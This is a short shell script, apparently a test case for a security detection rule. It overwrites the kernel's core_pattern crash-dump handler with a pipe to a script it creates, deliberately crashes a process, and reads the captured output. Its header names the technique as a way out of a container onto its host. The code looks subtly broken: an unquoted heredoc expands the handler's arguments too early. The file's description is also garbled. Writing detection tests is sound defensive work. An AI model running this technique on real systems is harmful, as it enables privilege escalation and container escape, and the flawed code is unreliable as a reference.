#!/bin/sh
# @file overwrite-the-core-pattern.sh
# @brief The program that takes the memory of the ones that crash is written over in kernel memory, and a program crashes on purpose.
# @author Santiago Caicedo
#
# source: a write to kernel memory, at core_pattern, which also takes a container with /proc mounted out to its host
# needs: cat mktemp rm mv chmod sleep
# expect: alert
# rule: P5
# severity: critical

was=$(cat /proc/sys/kernel/core_pattern)
d=$(mktemp -d) && trap 'echo "core $was" > "$1"; rm -r "$d"' EXIT
cat > "$d/own" <<END
#!/bin/sh
cat "$2" > "$d/part" && mv "$d/part" "$d/out"
END
chmod 755 "$d" "$d/own"
echo "core |$d/own" > "$1"
# The kernel does not wait for the script to end.
(sh -c 'kill -SEGV $$'; :) 2> /dev/null
n=0
while [ ! -e "$d/out" ] && [ "$n" -lt 50 ]; do
	sleep 0.1
	n=$((n + 1))
done
cat "$d/out"
